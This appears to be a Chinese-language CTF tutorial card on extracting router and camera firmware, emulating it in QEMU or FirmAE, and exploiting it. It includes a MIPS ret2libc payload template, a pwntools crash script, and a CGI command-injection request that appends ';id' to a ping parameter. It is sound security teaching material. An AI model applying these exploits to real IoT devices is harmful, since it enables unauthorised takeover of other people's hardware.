---
title: IoT 固件提取与 QEMU 仿真利用
categories: ["pwn"]
topics:
  - binwalk/unblob 固件切分
  - squashfs 与 UBI 提取
  - MIPS/ARM 架构识别
  - QEMU user 与 system 仿真
  - FirmAE/firmadyne 网络复现
  - NVRAM 与 init 脚本
  - MIPS 栈溢出与 ret2libc
  - httpd/CGI 命令注入
signals:
  - 附件是 .bin/.img/.trx/.chk/.tar.gz 固件镜像
  - binwalk 输出 squashfs/UBI/JFFS2 或高熵数据
  - strings 出现 BusyBox、NVRAM、/etc/init.d
  - 二进制为 MIPS/ARM，且多为静态链接或 uClibc
  - 题目给 Web 界面、httpd、CGI 或串口日志
load_when: 拿到路由器/摄像头固件或 IoT 二进制，需要提取文件系统、识别架构、用 QEMU 复现并做栈溢出/命令注入时加载。
---

# IoT 固件提取与 QEMU 仿真利用

> **适用版本**: 通用 Linux 主机；QEMU 6.x–11.x；FirmAE/firmadyne 以其 README 为准
> **最后更新**: 2026-11-29
> **覆盖**: 固件切分、squashfs/UBI、架构与 ABI、QEMU user/system、FirmAE 网络、NVRAM、MIPS/ARM 溢出与 ret2libc、httpd/CGI 注入
> **参考**: 见文末「参考来源」

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 文件名/题目描述是固件：`.bin`、`.img`、`.trx`、`.chk`、`.tar.gz`、`rootfs`、`firmware`。
- `binwalk` 命中 `Squashfs filesystem`、`UBI image`、`JFFS2 filesystem`、`TRX firmware header`，或熵图出现大段高熵。
- `strings` 出现 `BusyBox`、`/etc/init.d/rcS`、`nvram`、`httpd`、`mtd`、`/proc`。
- `file` 显示 `ELF 32-bit LSB executable, MIPS` / `ARM`，且常见 `statically linked` 或 `uClibc`。
- 题目提供 Web 登录页、CGI 路径、串口启动日志或“设备管理界面”：先找 httpd/CGI 的输入点。

### 5 分钟检查清单

```bash
file firmware.bin
binwalk firmware.bin
unblob firmware.bin
# 提取后
find . -maxdepth 3 -type f -name 'busybox' -o -name 'httpd'
readelf -h ./bin/busybox
readelf -l ./bin/httpd | head
strings ./bin/httpd | grep -i -E 'nvram|cgi|system|popen'
```

```bash
# 查看 init 与网络
cat squashfs-root/etc/init.d/rcS 2>/dev/null
ls -l squashfs-root/etc/init.d/
grep -R "nvram" squashfs-root/etc 2>/dev/null | head
```

### 现象与推断

| 现象 | 推断 | 下一步 |
|---|---|---|
| binwalk 只报 `gzip compressed data` | 外层是压缩包/加密容器 | 先解压，再看内层偏移 |
| `hsqs`/`sqsh` magic | squashfs，LE/BE 变体 | `unsquashfs` 失败换 `sasquatch` |
| `UBI#` magic | NAND UBI/UBIFS | 用 `ubireader_extract_files` |
| `readelf` 显示 MIPS | 参数走 `$a0-$a3`，有延迟槽 | 用 `qemu-mipsel -L` |
| 程序 `statically linked` | 不需 rootfs 也能跑 | `qemu-mipsel ./bin/httpd` |
| 运行报 interpreter not found | 缺 uClibc/ld.so | 加 `-L rootfs` 或拷入对应 loader |
| 一启动就找 NVRAM 失败 | 依赖 libnvram/共享内存 | 用 FirmAE 或 LD_PRELOAD 伪造 |

## 核心知识点

### 1. 固件容器与切分

- `binwalk` v3 是 Rust 重写版，基本用法 `binwalk FILE` 做识别与签名扫描；递归提取优先用 `unblob`（默认递归 10 层，输出 `FILE_extract/`，`--report` 生成 JSON）。
- unblob 依赖外部 extractor：`sasquatch`、`sasquatch-v4be`、`ubireader_extract_files`、`ubireader_extract_images`、`jefferson`、`simg2img`、`7z`、`debugfs`、`unar`、`zstd` 等；装不全时会跳过某些层，日志要看。
- squashfs magic：小端 `hsqs`、大端 `sqsh`；标准 `unsquashfs` 只认官方格式，厂商改过压缩参数/头字段时用 `sasquatch`（对 unsquashfs 打补丁，`./build.sh` 构建，`unsquashfs` 同名替换）。
- UBI/UBIFS：`ubireader_extract_files` 直接抽文件，`ubireader_extract_images` 抽整镜像，`ubireader_utils_info` 还原 mtd-utils 参数；NAND dump 可能有坏块/ECC，用 `-p`/`-e` 指定 PEB/LEB，`-s` 指定偏移。
- 其他常见容器：TRX（Netgear）、CHK（DD-WRT）、JFFS2、SquashFS+LZMA、带 header 的 tar；用 `dd` 按 binwalk 偏移切出内层再处理。

### 2. 文件系统与启动

- 解出 rootfs 后先看 `/etc/init.d/rcS`、`/etc/inittab`、`/etc/init.d/*`：确定 httpd、telnetd、nvram 的启动顺序与参数。
- NVRAM：很多路由器把配置放 `nvram`/共享内存，`nvram_get("key")` 读；仿真时缺 key 会导致 init 崩或 httpd 拿不到配置。
- `libnvram.so` 常依赖 `/dev/nvram` 或 mtd；qemu-user 下可用 firmadyne 的 libnvram 或 `LD_PRELOAD` 伪造返回值。
- Web 服务：`/etc/httpd.conf`、`/var/www`、`/cgi-bin`；先找 `system`/`popen`/`execve` 的 CGI，再找 URL 参数到这些函数的路径。
- 账户：`/etc/passwd`、`/etc/shadow`、`/etc/config`；硬编码口令/后门账户很常见。

### 3. 架构、ABI 与调用约定

- `readelf -h` 看 `Class`（ELF32/64）、`Data`（LE/BE）、`Machine`（MIPS/ARM/AArch64）、`Flags`（MIPS 的 `n32/o32`、ARM 的 hard-float）。
- MIPS O32：参数 `$a0-$a3`，返回值 `$v0`，返回地址 `$ra`，调用目标常在 `$t9`；分支后有延迟槽，ROP 里要放 `nop` 或有用指令。
- ARM32：参数 `r0-r3`，返回 `lr`；Thumb 与 ARM 指令集要分开，gadget 地址最低位可能表示 Thumb。
- AArch64：`x0-x7` 传参，`x30` 返回；无延迟槽，但 PAC/BTI 可能开启。
- 大小端决定 payload 打包：`context(arch='mips', endian='little')` 或 `endian='big'`；MIPS BE 路由器不少。

### 4. QEMU user 模式

- 用法：`qemu-mipsel -L ./rootfs ./bin/httpd`，`-L` 指定 ELF interpreter 前缀（默认 `/usr/local/qemu-<arch>`）。
- 调试：`-g 1234` 等 gdb，`gdb-multiarch ./bin/httpd` + `target remote :1234`；`QEMU_STRACE=1` 打印 syscall。
- 缺库：`readelf -l` 看 `interpreter`，把 rootfs 的 `ld-uClibc.so.0`/`libc.so.0` 路径对上；必要时 `-L` 指向解出的根。
- 限制：qemu-user 不模拟部分 ioctl/NVRAM/MTD；程序若依赖 `/dev`、网络端口、共享内存，转 system 模式或 FirmAE。
- 静态链接程序最适合 qemu-user 快速验漏洞；动态程序先解决 loader，再谈利用。

### 5. QEMU system 与 FirmAE/firmadyne

- Firmadyne：extractor 切固件 → `getArch.sh` 判架构 → `tar2db.py` 入库 → `makeImage.sh` 建镜像 → `inferNetwork.sh` 推网络 → `run.sh` 启动；日志 `qemu.initial.serial.log`。
- FirmAE 在 Firmadyne 上做 arbitration（`FIRMAE_BOOT`、`FIRMAE_NETWORK`、`FIRMAE_NVRAM`、`FIRMAE_KERNEL`、`FIRMAE_ETC`），官方称仿真成功率从 16.28% 提升到 79.36%。
- FirmAE 用法：`sudo ./run.sh -c <vendor> <firmware>` 检查、`-a` 分析、`-r` 运行/测 Web、`-d` 用户态调试（socat/nc 31337、telnet 31338）、`-b` 内核启动调试；以 `--help` 为准。
- 网络：QEMU 用 tap，主机侧建 bridge，给 guest 固定 IP；`run.sh` 生成不了通常是网络推断失败，手动指定网段。
- 内核崩/init 崩：先看串口日志，常见是 NVRAM key 缺失、`/etc` 覆盖不完整、init 路径错；可用 `init=/bin/sh` 绕过。

### 6. 漏洞模式

- 栈溢出：`strcpy`/`sprintf`/`gets` 处理 HTTP 头、表单、Cookie；MIPS 只能覆盖 `$ra`，要先 ROP 把 `/bin/sh` 地址放进 `$a0`、`system` 放进 `$t9` 再 `jalr $t9`。
- 命令注入：CGI 把参数拼进 `system()`/`popen()`；常见 `cmd`、`ping`、`host`、`ip`、`iface` 参数；用 `;`、`|`、`$()`、反引号。
- httpd 路径穿越/认证绕过：静态文件服务、`/cgi-bin`、`Authorization` 解析；先读二进制字符串找 URL 路由。
- 格式化字符串、整数溢出、堆溢出：在 httpd/UPnP 中常见；先确认架构与保护（`checksec` 对 MIPS 支持有限，用 `readelf` 看 GNU_STACK/GNU_RELRO）。

## 攻击链与解题流程

### Step 1：切分并提取

```bash
binwalk firmware.bin
unblob firmware.bin
ls firmware.bin_extract
# 若 squashfs 失败
sasquatch -d squashfs-root firmware.bin_extract/0.squashfs
```

前提：固件未加密；失败分支：全高熵/加密，改找串口/OTA 包/厂商源码，或从设备 flash dump 入手。

### Step 2：判架构与链接方式

```bash
file firmware.bin_extract/squashfs-root/bin/busybox
readelf -h firmware.bin_extract/squashfs-root/bin/httpd
readelf -l firmware.bin_extract/squashfs-root/bin/httpd | grep interpreter
```

记录 endian、bit、ABI；失败分支：`file` 只报 `data`，用 `binwalk -E`/`strings` 找 ELF header，或从 `/bin` 里挑已知 ELF。

### Step 3：qemu-user 跑起来

```bash
cp /usr/bin/qemu-mipsel squashfs-root/qemu-mipsel   # 动态版 chroot 会缺库，最好用 qemu-user-static
sudo chroot squashfs-root /qemu-mipsel -L . /bin/httpd
# 更常用：不 chroot，直接用 -L 指定根
qemu-mipsel -L squashfs-root -g 1234 squashfs-root/bin/httpd
```

前提：动态链接器的路径与 rootfs 匹配；失败分支：`interpreter not found` 先把 loader 与 libc 放对，`Exec format error` 换 qemu 架构。

### Step 4：定位输入点到危险函数

```bash
rabin2 -z squashfs-root/bin/httpd | grep -i -E 'cgi|cmd|system|/www'
rabin2 -i squashfs-root/bin/httpd | grep -E 'system|popen|strcpy|sprintf'
```

前提：有符号/字符串；失败分支： stripped 且无字符串，改用 Ghidra/IDA 追 `recv`→`strcpy` 数据流。

### Step 5：测崩溃与偏移

```python
from pwn import *
context(arch='mips', endian='little', os='linux')
io = process(['qemu-mipsel','-L','squashfs-root','squashfs-root/bin/httpd'])
payload = b'A'*0x100
io.sendline(payload)
io.wait()
print(io.corefile)
```

用 gdb-multiarch 看 `$ra` 是否被覆盖；失败分支：程序 fork 处理请求，需 `set follow-fork-mode child` 或直接打父进程。

### Step 6：MIPS ret2libc

```python
# gadget 示例：lw a0, 52(sp); lw t9, 64(sp); jalr t9; nop
# 1) 先溢出到 $ra，返回 gadget
payload  = b'A'*offset + p32(gadget_lw_a0_t9)
# 2) gadget 以它自己的 $sp 取参：在 [sp+52] 放 binsh、[sp+64] 放 system
#    必须先 gdb 在 gadget 首指令看 $sp，再算 pad；不能套固定公式
payload += b'B'*pad1 + p32(binsh_addr) + b'C'*pad2 + p32(system_addr)
```

前提：无 PIE/ASLR 或已泄露 libc；失败分支：gadget 难找，改用 `ret2dlresolve` 或直接调 `execve` 系统调用（MIPS `$v0=4011`，`$a0`=path，`$a1=0`）。

### Step 7：system 仿真与端到端 PoC

```bash
sudo ./run.sh -c netgear firmware.bin
sudo ./run.sh -r netgear firmware.bin
curl -v 'http://10.0.0.1/cgi-bin/ping?host=;id'
```

前提：FirmAE 能启动；失败分支：网络推断错就手动配 tap/bridge，NVRAM 错就换 FirmAE 的 arbitration 或 `LD_PRELOAD`。

## 常见变体与绕过

- **squashfs 厂商变体**：标准 `unsquashfs` 报错时用 `sasquatch`；大端用 `sqsh`/`sasquatch-v4be`。
- **UBI/UBIFS**：`ubireader_extract_files` 找不到时先 `ubireader_display_info` 看 PEB/LEB，再指定 `-p/-e/-s`。
- **加密固件**：全高熵且无签名，尝试已知密钥/设备侧提取；不要浪费时间盲扫。
- **ARM 而非 MIPS**：`qemu-arm -L`，参数 `r0-r3`；Thumb 代码用 `--thumb` 反汇编，gadget 地址加 1。
- **uClibc**：符号/偏移与 glibc 不同，`system` 可能不存在，改找 `execve` 或 `do_system`。
- **Fork/多线程 httpd**：崩溃不落在主进程，gdb 设 `follow-fork-mode child`，或在父进程 `accept` 前打。
- **ASLR**：嵌入式常关闭，但 QEMU system 可能开；先 `cat /proc/sys/kernel/randomize_va_space`。

## 工具与脚本模板

### 提取与识别

```bash
binwalk -E firmware.bin          # 熵图，找压缩/加密段
unblob -e out firmware.bin      # 递归提取
unsquashfs -l image.squashfs    # 列文件
ubireader_extract_files -o out ubi.img
```

### qemu-user + gdb

```bash
qemu-mipsel -L rootfs -g 1234 rootfs/bin/httpd &
gdb-multiarch rootfs/bin/httpd -ex 'set architecture mips' \
  -ex 'target remote :1234' -ex 'b *0x400000' -ex 'c'
```

### pwntools 模板（需实测偏移）

```python
from pwn import *
context(arch='mips', endian='little', os='linux', log_level='debug')
elf = ELF('rootfs/bin/httpd', checksec=False)
libc = ELF('rootfs/lib/libc.so.0', checksec=False)
io = process(['qemu-mipsel','-L','rootfs','rootfs/bin/httpd'])
# 先泄露，再构造 ROP；MIPS 记得填延迟槽
```

## 易错点与验证

| 易错点 | 现象 | 如何确认假设 |
|---|---|---|
| 把 squashfs 当标准格式 | `unsquashfs` 报 superblock 错 | 换 `sasquatch`，看 magic `hsqs/sqsh` |
| 忽略 endian | payload 打包后地址错 | `readelf -h` 的 `Data` 字段 |
| 动态程序直接跑 | `interpreter not found` | `readelf -l` 看 interpreter，补 `-L` |
| qemu-user 当完整设备 | NVRAM/ioctl 失败 | 转 FirmAE/QEMU system |
| MIPS 参数以为在栈上 | ROP 后 `$a0` 仍是旧值 | 用 `lw a0,...` gadget，gdb 看寄存器 |
| 忘记延迟槽 | `jalr` 后指令没执行 | 在 `jalr` 后放 `nop` 或有效指令 |
| httpd fork | 崩溃不出现 | `follow-fork-mode child` 或打父进程 |
| FirmAE 起不来 | 无 `run.sh`/无网络 | 看串口日志、手动配 tap/bridge、换 arbitration |

## 进阶方向

- 固件差分：拿两个版本比 `httpd`，快速定位补丁点与漏洞函数。
- 自动化仿真：FirmAE 批量跑固件，脚本化收集 Web 响应与崩溃。
- MIPS ROP 自动生成：用 `ropper --type jop`/`ROPgadget --mipsrop` 找参数 gadget。
- 设备侧利用：串口/UART 拿 shell、SPI flash 读全镜像、绕过签名启动。
- 内核/驱动：固件里的 `ko`、`/dev` ioctl、UPnP 守护进程，转 kernel pwn。

## 参考来源

- [Binwalk v3](https://github.com/ReFirmLabs/binwalk) — 访问于 2026-11-29
- [unblob 使用指南](https://unblob.org/guide/) — 访问于 2026-11-29
- [sasquatch（squashfs 厂商变体）](https://github.com/devttys0/sasquatch) — 访问于 2026-11-29
- [ubi_reader](https://github.com/jrspruitt/ubi_reader) — 访问于 2026-11-29
- [FirmAE](https://github.com/pr0v3rbs/FirmAE) — 访问于 2026-11-29
- [Firmadyne](https://github.com/firmadyne/firmadyne) — 访问于 2026-11-29
- [QEMU user-mode 文档](https://www.qemu.org/docs/master/user/main.html) — 访问于 2026-11-29
- [MIPS Return-to-libc](https://dont.cat/2023/02/20/return_to_libc_mips) — 访问于 2026-11-29
